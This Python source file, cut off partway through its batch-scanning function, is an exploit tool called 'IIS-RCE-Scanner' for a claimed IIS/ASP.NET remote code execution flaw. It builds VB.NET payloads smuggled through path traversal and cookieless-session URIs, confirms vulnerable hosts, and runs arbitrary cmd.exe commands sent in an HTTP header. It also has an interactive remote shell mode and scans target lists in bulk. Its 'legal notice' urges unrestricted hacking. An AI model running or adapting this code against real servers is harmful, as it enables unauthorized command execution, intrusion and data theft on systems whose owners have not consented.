"""IIS-RCE-Scanner — CVE-2026-142748

Targeted security assessment tool for IIS/ASP.NET Framework.
Authorized testing only.
"""

from __future__ import annotations

import argparse
import json
import os
import re
import socket
import ssl
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlsplit


class Config:
    """Static configuration constants."""
    LINE_SEP = "\u2028"
    QUOTE_OPEN = "\u201c"
    QUOTE_CLOSE = "\u201d"

    TAG_BEGIN = "NR:"
    TAG_PROBE = "IISSCAN-VERIFY-"
    TAG_DONE = "IISSCAN-FINISHED"

    OUT_NAME = "o"
    ERR_NAME = "e"

    HDR_CMD = "X-C"
    HDR_TOKEN = "X-NT"

    URI_SEG_LIMIT = 260
    PATH_LEN_THRESHOLD = 259
    DOT_COUNT = 8
    FILLER_STR = "s" * 42
    PATHINFO_SUFFIX = "?x"

    DEFAULT_TIMEOUT = 15.0
    PROBE_TIMEOUT = 120.0
    MAX_PROBE_FAILURES = 8
    PROBE_REQUEST_RETRIES = 1

    CACHE_FILENAME = ".iisscan_cache.json"
    SXS_DEFAULT_FILENAME = "winsxs.txt"


def _cache_path() -> str:
    return os.path.join(
        os.path.dirname(os.path.abspath(__file__)),
        Config.CACHE_FILENAME,
    )


def _configure_terminal():
    if os.name != "nt":
        return
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass


class Output:
    """Colored console output."""

    ENABLED = sys.stdout.isatty()
    if ENABLED:
        _configure_terminal()

    RESET = "\x1b[0m"
    BOLD = "\x1b[1m"
    RED = "\x1b[91m"
    GREEN = "\x1b[92m"
    YELLOW = "\x1b[93m"
    CYAN = "\x1b[96m"

    @classmethod
    def _paint(cls, text: str, *codes: str) -> str:
        if not cls.ENABLED:
            return str(text)
        return "".join(codes) + str(text) + cls.RESET

    @classmethod
    def info(cls, message: str = ""):
        print(cls._paint("[*]", cls.CYAN), message)

    @classmethod
    def ok(cls, message: str = ""):
        print(cls._paint("[+]", cls.GREEN, cls.BOLD), message)

    @classmethod
    def fail(cls, message: str = ""):
        print(cls._paint("[-]", cls.RED, cls.BOLD), message)

    @classmethod
    def caution(cls, message: str = ""):
        print(cls._paint("[!]", cls.YELLOW, cls.BOLD), message)


TOOL_BANNER = r"""
╔═════════════════════════════════════════════════════════╗
║  IIS-RCE-Scanner  ─  CVE-2026-142748                    ║
║  Targeted IIS/ASP.NET Framework security assessment too ║
║   BNCT_1360 & UmorMuhammad Umar & Haunted_bot &HEXSO2   ║
║             https://t.me/+hhVU6yP3kqxiMTVl              ║
╚══════════════════════════════════════════════════════════
"""

AUTHORIZATION_NOTICE = (
    "LEGAL NOTICE:\n"
    "  Assalamu Alaikum.\n"
    "  Use it as much as you like; there are no restrictions\n"
    "  or limitations. The more you hack, the more\n"
    "  experience you will gain.\n"
    "  Allah Hafiz."
)

FULL_DISCLAIMER = (
    AUTHORIZATION_NOTICE + "\n\n"
    "The software is provided \"AS IS\", without warranty of any kind,\n"
    "express or implied, including but not limited to warranties of\n"
    "merchantability, fitness for a particular purpose, and\n"
    "non-infringement. In no event shall the authors or copyright\n"
    "holders be liable for any claim, damages, or other liability,\n"
    "whether in an action of contract, tort, or otherwise, arising\n"
    "from, out of, or in connection with the software or the use\n"
    "or other dealings in the software."
)


def show_banner():
    print(Output._paint(TOOL_BANNER, Output.CYAN, Output.BOLD))
    for line in AUTHORIZATION_NOTICE.splitlines():
        Output.caution(line)
    print()


class SxSDatabase:
    """Manages candidate WinSxS directory names."""

    PREFIX = "Windows/WinSxS/"

    BUILTIN_ENTRIES = [
        "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
        "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
        "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
        "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
        "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
        "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
        "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    ]

    def __init__(self, filepath: Optional[str] = None):
        self._filepath = filepath or self._default_file()
        self._entries: Optional[List[str]] = None

    def _default_file(self) -> str:
        return os.path.join(
            os.path.dirname(os.path.abspath(__file__)),
            Config.SXS_DEFAULT_FILENAME,
        )

    def _load_from_file(self) -> List[str]:
        try:
            with open(self._filepath, "r", encoding="utf-8") as fp:
                content = fp.read()
        except OSError:
            return list(self.BUILTIN_ENTRIES)
        return self._parse(content)

    @staticmethod
    def _parse(raw: str) -> List[str]:
        results = []
        visited = set()
        for line in raw.splitlines():
            entry = line.split("#", 1)[0].strip()
            if not entry or entry in visited:
                continue
            visited.add(entry)
            results.append(entry)
        return results

    def entries(self) -> List[str]:
        if self._entries is None:
            loaded = self._load_from_file()
            self._entries = loaded if loaded else list(self.BUILTIN_ENTRIES)
        return self._entries


class LandingCache:
    """Persistent cache of successful landing points."""

    def __init__(self):
        self._path = _cache_path()
        self._lock = threading.Lock()

    def _key(self, args: argparse.Namespace) -> str:
        components = [args.target, args.technique]
        page = getattr(args, "page", None)
        if args.technique in ("page", "page-cookieless") and page:
            components.append(page)
        return "|".join(components)

    def _read_all(self) -> Dict[str, dict]:
        try:
            with open(self._path, "r", encoding="utf-8") as fp:
                raw = json.load(fp)
            return raw if isinstance(raw, dict) else {}
        except (OSError, ValueError):
            return {}

    def _write_all(self, data: Dict[str, dict]) -> None:
        try:
            with open(self._path, "w", encoding="utf-8") as fp:
                json.dump(data, fp, indent=2, ensure_ascii=False)
        except OSError:
            pass

    def get(self, args: argparse.Namespace) -> Optional[dict]:
        with self._lock:
            return self._read_all().get(self._key(args))

    def set(self, args: argparse.Namespace, landing: str) -> None:
        with self._lock:
            data = self._read_all()
            data[self._key(args)] = {
                "landing": landing,
                "timestamp": int(time.time()),
            }
            self._write_all(data)


_SAFE_CHARACTERS = frozenset(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "abcdefghijklmnopqrstuvwxyz"
    "0123456789"
    "-._~!$'()*+,;=:@&"
)

_UNSAFE_PATTERN = re.compile(r"[^A-Za-z0-9\-._~!$'()*+,;=:@&]")


def url_encode(text: str) -> str:
    """Percent-encode a string per RFC 3986 (safe characters preserved)."""
    return _UNSAFE_PATTERN.sub(
        lambda match: "".join(
            "%{:02X}".format(b) for b in match.group().encode("utf-8")
        ),
        text,
    )


def validate_payload(segment: str) -> None:
    """Ensure segment contains no forbidden characters."""
    forbidden = ("/", "?", "\\", "\r", "\n", "\x00")
    for ch in forbidden:
        if ch in segment:
            raise ValueError("Forbidden character {!r} in payload".format(ch))
    if '"' in segment:
        raise ValueError("ASCII double-quote not allowed in payload")


class VBBuilder:
    """Constructs VB.NET source payloads for various operations."""

    def __init__(self, *, include_colon: bool = True, cmd_from: str = "header"):
        self.include_colon = include_colon
        self.cmd_from = cmd_from

    def _header(self) -> str:
        prefix = ":" if self.include_colon else ""
        return prefix + Config.QUOTE_CLOSE + ",1)"

    def _probe_body(self) -> List[str]:
        qo, qc = Config.QUOTE_OPEN, Config.QUOTE_CLOSE
        return [
            "Dim r=HttpContext.Current.Response",
            "r.Write({qo}{tag}{qc} & HttpContext.Current.Request.Headers({qo}{hdr}{qc}) & {qo}:{qc} & System.Environment.MachineName)".format(
                qo=qo, qc=qc, tag=Config.TAG_BEGIN, hdr=Config.HDR_TOKEN
            ),
            "r.End",
        ]

    def _launch_body(self) -> List[str]:
        qo, qc = Config.QUOTE_OPEN, Config.QUOTE_CLOSE
        if self.cmd_from == "header":
            cmd_expr = "HttpContext.Current.Request.Headers({qo}{hdr}{qc})".format(
                qo=qo, qc=qc, hdr=Config.HDR_CMD
            )
        else:
            cmd_expr = "System.Environment.GetEnvironmentVariable({qo}NC{qc})".format(
                qo=qo, qc=qc
            )
        return [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo({qo}cmd{qc},{cmd})With{{.UseShellExecute=False}}).WaitForExit()".format(
                qo=qo, qc=qc, cmd=cmd_expr
            ),
        ]

    def _fetch_body(self) -> List[str]:
        qo, qc = Config.QUOTE_OPEN, Config.QUOTE_CLOSE
        return [
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & {qo}{out}{qc})".format(qo=qo, qc=qc, out=Config.OUT_NAME),
            "r.WriteFile(t & {qo}{err}{qc})".format(qo=qo, qc=qc, err=Config.ERR_NAME),
            "r.End",
        ]

    def build(self, operation: str) -> List[str]:
        if operation == "probe":
            body = self._probe_body()
        elif operation == "launch":
            body = self._launch_body()
        elif operation == "fetch":
            body = self._fetch_body()
        else:
            raise ValueError("Unknown operation: {!r}".format(operation))

        return [
            self._header(),
            "#If P=0",
            "End Sub",
            "Shared Sub New",
            *body,
            "End Sub",
            "Sub R(__ctrl)",
            "#Const P=1",
            "#End If",
        ]

    def render(self, operation: str) -> str:
        return Config.LINE_SEP.join(self.build(operation))


class URIBuilder:
    """Builds the traversal URI for various techniques."""

    def __init__(self, base_path: str = "/", dots: int = Config.DOT_COUNT,
                 max_segment: int = Config.URI_SEG_LIMIT):
        self.base_path = base_path
        self.dots = dots
        self.max_segment = max_segment

    @staticmethod
    def _make_segment(vb_body: str, nonce: str) -> str:
        seg = vb_body + Config.LINE_SEP + "'" + nonce
        validate_payload(seg)
        return seg

    def _validate_length(self, segment: str) -> None:
        if len(segment) > self.max_segment:
            raise SystemExit(
                "Segment length {} exceeds limit {} — http.sys will reject "
                "this with a 400. Shorten the payload or increase "
                "--max-segment. Hint: Config.TAG_BEGIN, HDR_TOKEN, HDR_CMD "
                "directly affect payload length.".format(
                    len(segment), self.max_segment)
            )

    @staticmethod
    def _cookie_less_route(base: str, segment: str, suffix: str, depth: int) -> str:
        return (
            base.rstrip("/")
            + "/(X(A))/" + url_encode(segment)
            + suffix
            + "/" + Config.FILLER_STR
            + "/..?" + "\\.." * depth
            + Config.PATHINFO_SUFFIX
        )

    def universal(self, target_rel: str, vb_body: str, nonce: str) -> str:
        segment = self._make_segment(vb_body, nonce)
        self._validate_length(segment)
        parts = target_rel.split("/")
        depth = 1 + self.dots + len(parts) + 1
        return self._cookie_less_route(
            self.base_path, segment,
            "/..." * self.dots + "/" + target_rel,
            depth,
        )

    def page(self, page_path: str, vb_body: str, nonce: str,
             min_segment: int = 250) -> str:
        raw = self._make_segment(vb_body, nonce)
        padded = "A" * max(0, min_segment - len(raw)) + raw
        self._validate_length(padded)
        return (
            self.base_path.rstrip("/") + "/" + url_encode(padded)
            + "/..%20/" + page_path.lstrip("/")
        )

    def page_cookieless(self, page_path: str, vb_body: str, nonce: str) -> str:
        segment = self._make_segment(vb_body, nonce)
        self._validate_length(segment)
        parts = page_path.strip("/").split("/")
        depth = 1 + 1 + len(parts) + 1
        return self._cookie_less_route(
            self.base_path, segment,
            "/..." + "/" + "/".join(parts),
            depth,
        )


class NetworkError(Exception):
    """Raised when a transport-level error occurs."""
    pass


class Transport:
    """Low-level HTTP client."""

    _tls_contexts: Dict[bool, ssl.SSLContext] = {}

    @classmethod
    def _get_tls_context(cls, verify: bool) -> ssl.SSLContext:
        cached = cls._tls_contexts.get(verify)
        if cached is not None:
            return cached
        ctx = ssl.create_default_context()
        if not verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        cls._tls_contexts[verify] = ctx
        return ctx

    @staticmethod
    def _open_socket(host: str, port: int, timeout: float) -> socket.socket:
        try:
            return socket.create_connection((host, port), timeout=timeout)
        except socket.gaierror as exc:
            raise NetworkError(
                "DNS resolution failed for {!r}: {}".format(host, exc))
        except socket.timeout:
            raise NetworkError(
                "Timed out connecting to {}:{} ({}s)".format(host, port, timeout))
        except ConnectionRefusedError:
            raise NetworkError(
                "Connection refused by {}:{}".format(host, port))
        except OSError as exc:
            raise NetworkError(
                "Socket error connecting to {}:{} — {}".format(host, port, exc))

    @staticmethod
    def _send_through_proxy(conn: socket.socket, host: str, port: int) -> None:
        try:
            conn.sendall(
                ("CONNECT {}:{} HTTP/1.1\r\nHost: {}:{}\r\n\r\n".format(
                    host, port, host, port)).encode("ascii")
            )
            response = bytearray()
            while b"\r\n\r\n" not in response:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                response.extend(chunk)
        except OSError as exc:
            conn.close()
            raise NetworkError("Proxy CONNECT failed: {}".format(exc))

    @staticmethod
    def _recv_complete(sock: socket.socket, timeout: float) -> bytes:
        sock.settimeout(timeout)
        chunks = []
        while True:
            try:
                data = sock.recv(65536)
            except socket.timeout:
                break
            except OSError:
                break
            if not data:
                break
            chunks.append(data)
        return b"".join(chunks)

    @staticmethod
    def _decode_chunked(body: bytes) -> bytes:
        pieces = []
        remaining = body
        while remaining:
            line, sep, tail = remaining.partition(b"\r\n")
            if not sep:
                return body
            try:
                size = int(line.split(b";", 1)[0], 16)
            except ValueError:
                return body
            if size == 0:
                return b"".join(pieces)
            pieces.append(tail[:size])
            remaining = tail[size + 2:]
        return b"".join(pieces)

    @classmethod
    def request(cls, target: str, path: str,
                headers: Optional[Dict[str, str]] = None,
                timeout: float = Config.DEFAULT_TIMEOUT,
                verify_tls: bool = False,
                proxy: Optional[str] = None) -> Tuple[str, bytes]:
        parsed = urlsplit(target)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            raise SystemExit("Target must be an http(s)://host[:port] URL")

        is_tls = parsed.scheme == "https"
        host = parsed.hostname
        port = parsed.port or (443 if is_tls else 80)

        request_lines = [
            "GET {} HTTP/1.1".format(path),
            "Host: {}".format(parsed.netloc),
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept: */*",
            "Accept-Encoding: identity",
            "Connection: close",
        ]
        for name, value in (headers or {}).items():
            request_lines.append("{}: {}".format(name, value))
        raw_request = ("\r\n".join(request_lines) + "\r\n\r\n").encode("ascii")

        if proxy:
            proxy_host, _, proxy_port = proxy.partition(":")
            sock = cls._open_socket(proxy_host, int(proxy_port or 8080), timeout)
            if is_tls:
                cls._send_through_proxy(sock, host, port)
        else:
            sock = cls._open_socket(host, port, timeout)

        try:
            if is_tls:
                ctx = cls._get_tls_context(verify_tls)
                try:
                    sock = ctx.wrap_socket(sock, server_hostname=host)
                except ssl.SSLCertVerificationError as exc:
                    raise NetworkError("TLS verification failed: {}".format(exc))
                except ssl.SSLError as exc:
                    raise NetworkError("TLS handshake failed: {}".format(exc))
                except OSError as exc:
                    raise NetworkError("TLS handshake interrupted: {}".format(exc))

            sock.settimeout(timeout)
            try:
                sock.sendall(raw_request)
            except OSError as exc:
                raise NetworkError("Failed to send request: {}".format(exc))

            raw_response = cls._recv_complete(sock, timeout)
        finally:
            try:
                sock.close()
            except OSError:
                pass

        head_bytes, sep, body_bytes = raw_response.partition(b"\r\n\r\n")
        if b"transfer-encoding: chunked" in head_bytes.lower():
            body_bytes = cls._decode_chunked(body_bytes)
        return head_bytes.decode("latin-1"), body_bytes


class Diagnostics:
    """Translates HTTP status codes and response fragments into guidance."""

    @staticmethod
    def explain(status: str, body: str = "") -> str:
        if "IpRestrictionModule" in body:
            return ("IpRestrictionModule blocked — source IP not whitelisted.")
        if "RequestFilteringModule" in body:
            return ("RequestFilteringModule rejected — check fileExtensions, "
                    "hiddenSegments, denyUrlSequences.")
        if "UrlAuthorizationModule" in body:
            return "UrlAuthorizationModule rejected — web.config rule."
        if "CustomErrorModule" in body or "httpErrors" in body:
            return "Response rewritten by httpErrors/customErrors."
        if "302" in status:
            return "302 redirect — auth required or file not found."
        if "400" in status:
            return ("400 Bad Request — targetFramework >= 4.6.2, "
                    "reduced maxUrlLength, or not ASP.NET.")
        if "404" in status:
            return ("404 — WinSxS name doesn't match. Try --winsxs with "
                    "exact name from `dir C:\\Windows\\WinSxS\\*aspnet_webadmin*`.")
        if "500" in status:
            return "500 — page parsed but failed to compile (patched?)."
        if "403" in status:
            return "403 — blocked at IIS layer."
        return "No known pattern matched. Use --verbose."


@dataclass
class ProbeResult:
    """Outcome of a vulnerability check."""
    vulnerable: bool = False
    machine_name: Optional[str] = None
    landing_path: Optional[str] = None
    attempts: int = 0
    status_counts: Dict[str, int] = field(default_factory=dict)
    last_body: str = ""
    last_status: str = ""
    error: Optional[str] = None


class Prober:
    """Executes vulnerability checks."""

    def __init__(self, args: argparse.Namespace):
        self.args = args
        self.sxs = SxSDatabase(getattr(args, "winsxs_file", None))
        self.uri_builder = URIBuilder(
            base_path=args.base_path,
            dots=getattr(args, "dots", Config.DOT_COUNT),
            max_segment=getattr(args, "max_segment", Config.URI_SEG_LIMIT),
        )

    def _resolve_targets(self) -> List[str]:
        if self.args.technique in ("page", "page-cookieless"):
            return [""]
        if self.args.page_path:
            return [self.args.page_path]

        explicit = list(getattr(self.args, "winsxs", None) or [])
        entries = explicit if explicit else self.sxs.entries()

        resolved = []
        for entry in entries:
            entry = entry.replace("\\", "/")
            if entry.startswith(SxSDatabase.PREFIX) or "/" in entry:
                resolved.append(entry)
            else:
                resolved.append(SxSDatabase.PREFIX + entry + "/default.aspx")
        return resolved

    def _needs_colon(self) -> bool:
        return self.args.technique != "page"

    def _send_attempt(self, target_rel: str, nonce: str,
                      headers: Dict[str, str], payload: str,
                      retries: int = 2) -> Optional[Tuple[str, bytes, str]]:
        last_error: Optional[NetworkError] = None
        for _ in range(retries):
            try:
                return self._perform_request(target_rel, nonce, headers, payload)
            except NetworkError as exc:
                last_error = exc
        if last_error:
            raise last_error
        return None

    def _perform_request(self, target_rel: str, nonce: str,
                         headers: Dict[str, str], payload: str
                         ) -> Optional[Tuple[str, bytes, str]]:
        if self.args.technique == "page":
            path = self.uri_builder.page(self.args.page, payload, nonce)
        elif self.args.technique == "page-cookieless":
            path = self.uri_builder.page_cookieless(self.args.page, payload, nonce)
        else:
            path = self.uri_builder.universal(target_rel, payload, nonce)

        if self.args.dry_run:
            print("GET " + path)
            return None

        head, body = Transport.request(
            self.args.target, path,
            headers=headers,
            timeout=self.args.timeout,
            verify_tls=getattr(self.args, "verify_tls", False),
            proxy=self.args.proxy,
        )
        status_line = head.split("\r\n", 1)[0] if head else "(empty)"

        if self.args.verbose:
            print("--- response head ---")
            print(head)
            print("--- body ({} bytes) ---".format(len(body)))
            print(body[:800].decode("latin-1", "replace"))

        return status_line, body, path

    def probe(self, quiet: bool = False) -> ProbeResult:
        result = ProbeResult()
        nonce = self.args.nonce or uuid.uuid4().hex[:8]
        token = uuid.uuid4().hex
        builder = VBBuilder(include_colon=self._needs_colon())
        payload = builder.render("probe")

        targets = self._resolve_targets()
        total_targets = len(targets)
        net_failures = 0
        total_failures = 0

        probe_timeout = getattr(self.args, "probe_timeout", Config.PROBE_TIMEOUT)
        max_failures = getattr(self.args, "max_probe_failures",
                               Config.MAX_PROBE_FAILURES)
        probe_retries = getattr(self.args, "probe_retries",
                                Config.PROBE_REQUEST_RETRIES)

        deadline = time.time() + probe_timeout
        start_time = time.time()

        for idx, target_rel in enumerate(targets):
            elapsed = time.time() - start_time
            if elapsed > probe_timeout:
                result.error = "probe timeout ({:.0f}s) after {}/{} attempts".format(
                    probe_timeout, result.attempts, total_targets)
                if not quiet:
                    Output.caution(
                        "Probe timeout ({:.0f}s) — {}/{} attempted".format(
                            probe_timeout, result.attempts, total_targets))
                break

            label = target_rel or self.args.page or "(webroot)"
            result.attempts += 1

            if not quiet and idx > 0 and idx % 5 == 0:
                Output.info("Progress: {}/{} ({:.0f}s)".format(
                    idx, total_targets, elapsed))

            try:
                response = self._send_attempt(
                    target_rel, nonce,
                    {Config.HDR_TOKEN: token}, payload,
                    retries=probe_retries)
                net_failures = 0
            except NetworkError as exc:
                net_failures += 1
                total_failures += 1
                result.error = str(exc).splitlines()[0]
                if not quiet:
                    Output.caution("{} network error: {}".format(
                        label, str(exc).splitlines()[0]))
                if net_failures >= 3:
                    result.error = "3 consecutive network failures"
                    if not quiet:
                        Output.fail("3 consecutive failures — giving up")
                    break
                if total_failures >= max_failures:
                    result.error = "{} total network failures".format(
                        total_failures)
                    if not quiet:
                        Output.fail("Too many failures — giving up")
                    break
                continue

            if response is None:
                continue

            status, body, _ = response
            text = body.decode("latin-1", "replace")
            result.last_body = text
            result.last_status = status
            result.status_counts[status] = result.status_counts.get(status, 0) + 1

            if not quiet:
                Output.info("{} -> {}".format(label, status))

            marker = Config.TAG_BEGIN + token + ":"
            if marker in text:
                name = text.split(marker, 1)[1]
                name = re.split(r"[\s<>&\"']", name, 1)[0]
                result.vulnerable = True
                result.machine_name = name
                result.landing_path = target_rel
                return result

            if self.args.stop_on_first:
                break

        return result


class ShellRunner:
    """Runs commands on a vulnerable target."""

    def __init__(self, args: argparse.Namespace, prober: Prober):
        self.args = args
        self.prober = prober
        self.builder = VBBuilder(include_colon=prober._needs_colon())

    @staticmethod
    def _decode_output(data: bytes) -> str:
        for encoding in ("utf-8", "cp936", "cp437", "cp1252"):
            try:
                return data.decode(encoding)
            except UnicodeDecodeError:
                continue
        return data.decode("latin-1", "replace")

    @staticmethod
    def _wrap_command(command: str) -> str:
        redirect = (
            " > %TEMP%\\{} 2> %TEMP%\\{}".format(
                Config.OUT_NAME, Config.ERR_NAME)
        )
        return (
            "/c (" + command + ")" + redirect
            + " & echo " + Config.TAG_DONE + ">>%TEMP%\\" + Config.OUT_NAME
        )

    def run_once(self, targets: List[str], command: str
                 ) -> Tuple[bool, str, str, str, int, int, str, Optional[str]]:
        spawn_payload = self.builder.render("launch")
        fetch_payload = self.builder.render("fetch")
        cmdline = self._wrap_command(command)

        retries = getattr(self.args, "read_retries", 3)
        delay = getattr(self.args, "read_delay", 0.5)

        tried = 0
        viable = 0
        net_failures = 0
        last_status = ""
        last_body = ""

        for target_rel in targets:
            tried += 1
            try:
                status1, body1, _ = self.prober._send_attempt(
                    target_rel, uuid.uuid4().hex[:8],
                    {Config.HDR_CMD: cmdline},
                    spawn_payload)
                net_failures = 0
            except NetworkError as exc:
                net_failures += 1
                last_status = str(exc).splitlines()[0]
                if net_failures >= 3:
                    Output.fail("3 consecutive network failures")
                    break
                continue

            last_status = status1
            last_body = self._decode_output(body1)

            if " 200 " not in status1 and " 500 " not in status1:
                if self.args.stop_on_first:
                    break
                continue

            viable += 1
            for _ in range(retries):
                try:
                    status2, body2, _ = self.prober._send_attempt(
                        target_rel, uuid.uuid4().hex[:8], {},
                        fetch_payload)
                except NetworkError as exc:
                    last_status = str(exc).splitlines()[0]
                    break

                text = self._decode_output(body2)
                if Config.TAG_DONE in text:
                    stdout_part, _, stderr_part = text.partition(Config.TAG_DONE)
                    return (
                        True,
                        stdout_part.rstrip("\r\n"),
                        stderr_part.strip("\r\n"),
                        status1, tried, viable, last_body, target_rel,
                    )
                if " 200 " not in status2:
                    break
                time.sleep(delay)

            if self.args.stop_on_first:
                break

        return (False, "", "", last_status, tried, viable, last_body, None)


class CommandHandlers:
    """Top-level command dispatchers."""

    @staticmethod
    def check(args: argparse.Namespace) -> int:
        Output.info("target    : {}".format(args.target))
        Output.info("technique : {}".format(args.technique))

        prober = Prober(args)
        result = prober.probe(quiet=False)

        if result.vulnerable:
            Output.ok("VULNERABLE  machine={}".format(
                Output._paint(result.machine_name, Output.GREEN, Output.BOLD)))
            LandingCache().set(args, result.landing_path)
            return 0

        if args.dry_run:
            return 0

        Output.caution("Vulnerability not confirmed.")
        if result.status_counts:
            most_common = max(result.status_counts,
                              key=result.status_counts.get)
            Output.caution("{attempts} attempts, most common status: "
                           "{status} ({count}x)".format(
                               attempts=result.attempts,
                               status=most_common,
                               count=result.status_counts[most_common]))
            Output.caution(Diagnostics.explain(most_common, result.last_body))
        elif result.error:
            Output.caution("Network issue: {}".format(result.error))
        return 1

    @staticmethod
    def _verify_rce(args: argparse.Namespace, landing: str,
                    runner: ShellRunner
                    ) -> Tuple[bool, Optional[str], Optional[str]]:
        if landing is None:
            return False, None, "no landing point available"

        probe_marker = Config.TAG_PROBE + uuid.uuid4().hex[:8]
        probe_command = "echo " + probe_marker

        try:
            ok, out, err, status, tried, viable, body, hit = runner.run_once(
                [landing], probe_command)
        except Exception as exc:
            return False, None, "{}: {}".format(type(exc).__name__, exc)

        if not ok:
            if viable == 0:
                first_line = status.split("\r\n", 1)[0] if status else "?"
                return False, None, "exec never compiled (status: {})".format(
                    first_line)
            return False, None, "exec ran but read-back failed"

        if probe_marker in out:
            return True, probe_marker, None

        return False, None, "probe marker absent from stdout"

    @staticmethod
    def exec(args: argparse.Namespace) -> int:
        if args.shell:
            return CommandHandlers._shell(args)

        if not args.cmd:
            raise SystemExit("exec requires --cmd or --shell")

        prober = Prober(args)
        runner = ShellRunner(args, prober)
        targets = prober._resolve_targets()

        if args.dry_run:
            cmdline = ShellRunner._wrap_command(args.cmd)
            builder = VBBuilder(include_colon=prober._needs_colon())
            Output.info("--- request 1: launch ---")
            prober._perform_request(
                targets[0], args.nonce or "deadbeef",
                {Config.HDR_CMD: cmdline}, builder.render("launch"))
            Output.info("--- request 2: fetch ---")
            prober._perform_request(
                targets[0], args.nonce or "deadbeef", {},
                builder.render("fetch"))
            return 0

        Output.info("target  : {}".format(args.target))
        Output.info("command : {}".format(args.cmd))

        ok, out, err, status, tried, viable, body, hit = runner.run_once(
            targets, args.cmd)
        if ok:
            if hit:
                LandingCache().set(args, hit)
            if out:
                sys.stdout.write(out + "\n")
            if err:
                sys.stderr.write(err + "\n")
            return 0

        CommandHandlers._report_failure(args, status, tried, viable, body)
        return 1

    @staticmethod
    def _report_failure(args, status, tried, viable, body):
        if viable == 0:
            Output.fail(
                "{} landing points never compiled (last status: {})".format(
                    tried, status or "(no response)"))
            Output.fail(Diagnostics.explain(status, body))
            if args.base_path in ("", "/"):
                Output.fail("If the target is a sub-app, specify --base-path.")
        else:
            Output.fail(
                "Command ran but output couldn't be read back (spawn={})"
                .format(status))

    @staticmethod
    def _probe_landing(args, runner, targets) -> Optional[str]:
        cached = LandingCache().get(args)
        if cached and cached.get("landing"):
            landing = cached["landing"]
            Output.info("Using cached landing: {}".format(landing))
            ok, _, _, _, _, _, _, _ = runner.run_once(
                [landing], "echo " + Config.TAG_BEGIN + "PROBE")
            if ok:
                Output.ok("Cached landing works")
                return landing
            Output.caution("Cached landing is stale — rescanning")

        Output.info("Scanning {} candidate landings...".format(len(targets)))
        for target in targets:
            ok, _, _, _, _, _, _, _ = runner.run_once(
                [target], "echo " + Config.TAG_BEGIN + "PROBE")
            if ok:
                LandingCache().set(args, target)
                Output.ok("Landing point: {}".format(target or "/"))
                return target

        return None

    @staticmethod
    def _shell(args: argparse.Namespace) -> int:
        if args.dry_run:
            Output.fail("--shell and --dry-run are incompatible")
            return 1

        try:
            import readline  # noqa
        except ImportError:
            pass

        prober = Prober(args)
        runner = ShellRunner(args, prober)
        targets = prober._resolve_targets()

        Output.info("target    : {}".format(args.target))
        Output.info("technique : {}".format(args.technique))

        landing = CommandHandlers._probe_landing(args, runner, targets)
        if landing is None:
            Output.fail("No usable landing point — cannot enter shell")
            return 1

        print()
        print(Output._paint("SHELL MODE", Output.RED, Output.BOLD))
        print()
        Output.info("Enter commands; 'cd' changes directory; 'exit' leaves")
        print()

        cwd = None
        while True:
            try:
                prompt = (cwd + "> ") if cwd else "iisscan> "
                line = input(Output._paint(prompt, Output.CYAN, Output.BOLD))
            except EOFError:
                print()
                break
            except KeyboardInterrupt:
                print()
                continue

            cmd = line.strip()
            if not cmd:
                continue

            low = cmd.lower()
            if low in ("exit", "quit"):
                break

            if low == "cd" or low.startswith("cd "):
                arg = cmd[2:].strip() or "."
                cd_cmd = 'cd /d "' + arg + '" && cd'
                full_cmd = cd_cmd if not cwd else 'cd /d "' + cwd + '" && ' + cd_cmd
                try:
                    ok, out, err, status, tried, viable, body, _ = runner.run_once(
                        [landing], full_cmd)
                except KeyboardInterrupt:
                    print()
                    continue

                if ok and out.strip():
                    cwd = out.strip().splitlines()[-1]
                    print(cwd)
                else:
                    Output.fail("cd failed")
                    if err:
                        print(err)
                    cwd = None
                continue

            full = cmd if not cwd else 'cd /d "' + cwd + '" && ' + cmd
            try:
                ok, out, err, status, tried, viable, body, _ = runner.run_once(
                    [landing], full)
            except KeyboardInterrupt:
                print()
                Output.caution("Command interrupted")
                continue

            if ok:
                if out:
                    sys.stdout.write(out + "\n")
                if err:
                    sys.stderr.write(err + "\n")
                continue

            CommandHandlers._report_failure(args, status, tried, viable, body)

        Output.ok("Shell exited")
        return 0

    @staticmethod
    def batch(args: argparse.Namespace) -> int:
        try:
            with open(args.targets_file, "r", encoding="utf-8") as fp:
                content = fp.read()
        except OSError as exc:
            raise SystemExit("Cannot read {}: {}".format(args.targets_file, exc))

        targets = []
        seen = set()
        for line in content.splitlines():
            line = line.split("#", 1)[0].strip()
            if not line or line in seen:
                continue
            seen.add(line)
            targets.append(line)

        if not targets:
            raise SystemExit("No targets found in {}".format(args.targets_file))

        if args.limit:
            targets = targets[:args.limit]

        Output.info("Batch     : {} targets".format(len(targets)))
        Output.info("Workers   : {}".format(args.workers))
        Output.info("Technique : {}".format(args.technique))
        if args.verify_rce:
            Output.info("Verification : enabled")
        Output.info("Output    : {}".format(args.output or "(not set)"))
        if args.verify_rce and args.suspicious_output:
            Output.info("Suspicious : {}".format(args.suspicious_output))
        Output.info("Probe timeout: {:.0f}s per target".format(
